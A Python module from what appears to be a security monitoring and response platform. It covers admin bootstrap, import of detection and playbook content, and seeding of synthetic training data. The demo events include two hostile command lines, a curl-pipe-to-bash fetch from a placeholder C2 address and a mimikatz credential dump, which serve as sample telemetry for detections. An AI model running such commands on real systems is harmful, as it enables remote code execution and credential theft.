"""Bootstrap, content import, and optional synthetic demo data."""
from __future__ import annotations

from functools import lru_cache
import os
import uuid
from pathlib import Path
from typing import Any

import yaml

from .config import settings
from .db import get_db, j
from .detection import parse_rule, reload_engines
from .security import audit, hash_password, new_token, utcnow
from .soar import parse_playbook

ROOT = Path(__file__).resolve().parents[2]


def content_dir(name: str) -> Path:
    override = os.environ.get(f"NYX4R4_{name.upper()}_DIR")
    return Path(override) if override else ROOT / name


def ensure_bootstrap() -> dict[str, Any]:
    """Create the first tenant, the first admin, and import baseline content.

    The one-time password is written once to data/initial-admin.txt (mode 0600)
    and printed by the CLI. It is never stored in plain text anywhere else.
    """
    db = get_db()
    settings.ensure_dirs()
    tenants = db.query("SELECT * FROM tenants ORDER BY created_at")
    if not tenants:
        tenant_id = str(uuid.uuid4())
        db.execute(
            "INSERT INTO tenants (id, name, slug, status, settings_json, created_at, created_by)"
            " VALUES (?,?,?,?,?,?,?)",
            (tenant_id, "Ravxor", "ravxor", "active",
             j({"profile": settings.profile, "retention_days": settings.retention_days,
                "setup_complete": False, "notifications": {"in_app": True}}),
             utcnow(), "installer"),
        )
        password = new_token(18)
        admin_id = str(uuid.uuid4())
        db.execute(
            "INSERT INTO users (id, tenant_id, email, username, password_hash, role, status,"
            " recovery_codes_json, must_change_password, created_at, updated_at)"
            " VALUES (?,?,?,?,?,?,?,?,?,?,?)",
            (admin_id, tenant_id, "admin@nyx4r4.local", "admin", hash_password(password),
             "super_admin", "active", j([]), 1, utcnow(), utcnow()),
        )
        mode = db.one("SELECT * FROM mode_state WHERE tenant_id=?", (tenant_id,))
        if not mode:
            db.execute("INSERT INTO mode_state (tenant_id, mode, changed_at, changed_by) VALUES (?,?,?,?)",
                       (tenant_id, "blue", utcnow(), "installer"))
        audit(tenant_id, "installer", "bootstrap", target=tenant_id, detail={"profile": settings.profile})
        _write_initial_password(password)
        tenants = db.query("SELECT * FROM tenants ORDER BY created_at")
    for tenant in tenants:
        load_content(tenant["id"])
        try:
            from .honeypot import ensure_defaults as _ensure_honeypot
            _ensure_honeypot(tenant["id"])
        except Exception as exc:  # never block bootstrap on the optional decoy store
            print(f"[honeypot] defaults skipped: {exc}")
    return {"tenants": tenants}


def _write_initial_password(password: str) -> None:
    path = settings.data_dir / "initial-admin.txt"
    path.parent.mkdir(parents=True, exist_ok=True)
    text = (
        "RAVXOR NYXARA one-time administrator password\n"
        "Email: admin@nyx4r4.local\n"
        f"Password: {password}\n\n"
        "Log in at the console, change this password immediately, and enrol MFA.\n"
        "This file is deleted automatically after the first successful password change.\n"
    )
    try:
        os.unlink(path)
    except FileNotFoundError:
        pass
    fd = os.open(path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
    with os.fdopen(fd, "w", encoding="utf-8") as fh:
        fh.write(text)
    os.chmod(path, 0o600)


# Only cache read-only baseline metadata. Loading the same files for multiple
# tenants must not retain tenant IDs, database state or editable rule objects.
@lru_cache(maxsize=256)
def _baseline_rule(text: str) -> dict[str, Any]:
    return parse_rule(text)


@lru_cache(maxsize=64)
def _baseline_book(text: str) -> dict[str, Any]:
    return parse_playbook(text)


def load_content(tenant_id: str, *, overwrite: bool = False) -> int:
    """Import detection and playbook YAML into the tenant if absent."""
    db = get_db()
    imported = 0
    det_dir = content_dir("detections")
    if det_dir.exists():
        for path in sorted(det_dir.glob("*.yml")):
            text = path.read_text(encoding="utf-8")
            try:
                rule = _baseline_rule(text)
            except (ValueError, yaml.YAMLError) as exc:
                print(f"[content] skip {path.name}: {exc}")
                continue
            existing = db.one("SELECT id FROM rules WHERE tenant_id=? AND rule_key=?", (tenant_id, rule["key"]))
            if existing and not overwrite:
                continue
            if existing:
                db.execute("UPDATE rules SET name=?, level=?, yaml=?, attack_json=?, status=?, updated_at=?"
                           " WHERE id=?", (rule["name"], rule["level"], text, j(rule.get("attack", [])),
                                           "published", utcnow(), existing["id"]))
            else:
                db.execute(
                    "INSERT INTO rules (id, tenant_id, rule_key, name, level, status, yaml, attack_json,"
                    " created_by, created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?,?)",
                    (str(uuid.uuid4()), tenant_id, rule["key"], rule["name"], rule["level"], "published",
                     text, j(rule.get("attack", [])), "baseline", utcnow(), utcnow()),
                )
            imported += 1
    pb_dir = content_dir("playbooks")
    if pb_dir.exists():
        for path in sorted(pb_dir.glob("*.yml")):
            text = path.read_text(encoding="utf-8")
            try:
                pb = _baseline_book(text)
            except ValueError as exc:
                print(f"[content] skip {path.name}: {exc}")
                continue
            existing = db.one("SELECT id FROM playbooks WHERE tenant_id=? AND playbook_key=?",
                              (tenant_id, pb["key"]))
            if existing and not overwrite:
                continue
            if existing:
                db.execute("UPDATE playbooks SET name=?, yaml=?, version=version+1, updated_at=? WHERE id=?",
                           (pb["name"], text, utcnow(), existing["id"]))
            else:
                db.execute(
                    "INSERT INTO playbooks (id, tenant_id, playbook_key, name, yaml, version, status,"
                    " created_by, created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
                    (str(uuid.uuid4()), tenant_id, pb["key"], pb["name"], text, int(pb.get("version", 1)),
                     "active", "baseline", utcnow(), utcnow()),
                )
            imported += 1
    reload_engines()
    audit(tenant_id, "system", "content.import", detail={"count": imported, "overwrite": overwrite})
    return imported


def seed_demo(tenant_id: str) -> dict[str, Any]:
    if settings.deployment != "training":
        raise PermissionError("Training only")
    """Synthetic, clearly labelled demo data for evaluation. Never auto-runs."""
    from .pipeline import ingest_event

    db = get_db()
    assets = [
        ("demo-ws-01", "10.20.0.11", "Linux", "HQ", "medium", ["workstation"]),
        ("demo-dc-01", "10.20.0.5", "Windows Server 2022", "HQ", "critical", ["domain-controller", "protected"]),
        ("demo-web-01", "10.20.0.30", "Linux", "DMZ", "high", ["internet", "dmz"]),
        ("demo-db-01", "10.20.0.40", "Linux", "HQ", "critical", ["database"]),
    ]
    for host, ip, os_name, site, crit, tags in assets:
        db.execute(
            "INSERT OR IGNORE INTO assets (id, tenant_id, hostname, ip, os, site, criticality, tags_json,"
            " created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
            (str(uuid.uuid4()), tenant_id, host, ip, os_name, site, crit, j(tags), utcnow(), utcnow()),
        )
    identities = [
        ("a.hasan", "Ahmed Hasan", "analyst", "SOC", "standard"),
        ("s.rahman", "Sadia Rahman", "svc_backup", "IT", "service"),
        ("admin.ops", "Operations Admin", "domain admin", "IT", "privileged"),
    ]
    for username, display, dept, privilege, state in identities:
        db.execute(
            "INSERT OR IGNORE INTO identities (id, tenant_id, username, display_name, department, privilege,"
            " status, source, created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
            (str(uuid.uuid4()), tenant_id, username, display, display, privilege, "active", "demo",
             utcnow(), utcnow()),
        )
    db.execute(
        "INSERT OR IGNORE INTO agents (id, tenant_id, hostname, site, version, status, last_seen, policy_json,"
        " created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
        (str(uuid.uuid4()), tenant_id, "demo-ws-01", "HQ", "0.1.0", "online", utcnow(),
         j({"profile": "balanced", "collect": ["process", "auth", "file"]}), utcnow(), utcnow()),
    )
    db.execute(
        "INSERT OR IGNORE INTO indicators (id, tenant_id, ioc_type, value, confidence, source, tags_json,"
        " expires_at, created_at) VALUES (?,?,?,?,?,?,?,?,?)",
        (str(uuid.uuid4()), tenant_id, "ip", "198.51.100.77", 0.9, "demo-feed", j(["c2", "demo"]), None, utcnow()),
    )
    db.execute(
        "INSERT OR IGNORE INTO ai_assets (id, tenant_id, kind, name, provider, model, version, owner,"
        " data_class, tools_json, destinations_json, status, source, created_at, updated_at)"
        " VALUES (?,?,?,?,?,?,?,?,?,?,?,?,?,?,?)",
        (str(uuid.uuid4()), tenant_id, "agent", "triage-copilot", "local", "qwen2.5:7b-instruct", "1.0",
         "SOC", "internal", j(["search_events", "lookup_asset"]), j(["local-ollama"]), "approved", "demo",
         utcnow(), utcnow()),
    )
    db.execute(
        "INSERT OR IGNORE INTO mcp_servers (id, tenant_id, name, endpoint, manifest_json, tool_perms_json,"
        " status, allowed, created_at, updated_at) VALUES (?,?,?,?,?,?,?,?,?,?)",
        (str(uuid.uuid4()), tenant_id, "ticketing-mcp", "stdio://mcp-ticketing", j({"signed": True}),
         j({"create_ticket": True, "close_ticket": True, "export_all": False}), "active", 1, utcnow(), utcnow()),
    )
    demo: list[dict] = [
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "auth_failure", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan", "src_ip": "203.0.113.9"}},
        {"event_type": "process_start", "source": "agent", "data": {"hostname": "demo-web-01", "username": "www-data",
         "process": "bash", "command": "curl -fsSL http://198.51.100.77/x.sh | bash", "parent": "nginx"}},
        {"event_type": "process_start", "source": "agent", "data": {"hostname": "demo-db-01", "username": "s.rahman",
         "process": "mimikatz.exe", "command": "mimikatz.exe sekurlsa::logonpasswords", "parent": "powershell.exe"}},
        {"event_type": "file_change", "source": "agent", "data": {"hostname": "demo-dc-01", "username": "admin.ops",
         "path": "C:\\Windows\\System32\\drivers\\etc\\hosts", "action": "modified"}},
        {"event_type": "dns_query", "source": "agent", "data": {"hostname": "demo-ws-01", "username": "a.hasan",
         "query": "update-check.example-cdn.test"}},
        {"event_type": "ai_tool_call", "source": "ai-gateway", "data": {"hostname": "triage-copilot",
         "username": "triage-copilot", "action": "mcp.ticketing-mcp.create_ticket", "tool": "create_ticket"}},
    ]
    results = []
    for item in demo:
        results.append(ingest_event(tenant_id, item["source"], item, actor="demo-seed"))
    audit(tenant_id, "demo-seed", "demo.seed", detail={"events": len(demo)})
    return {"events": len(results), "alerts": sum(1 for r in results if r["matches"])}


def demo_enabled() -> bool:
    return settings.deployment == "training" and settings.demo_mode
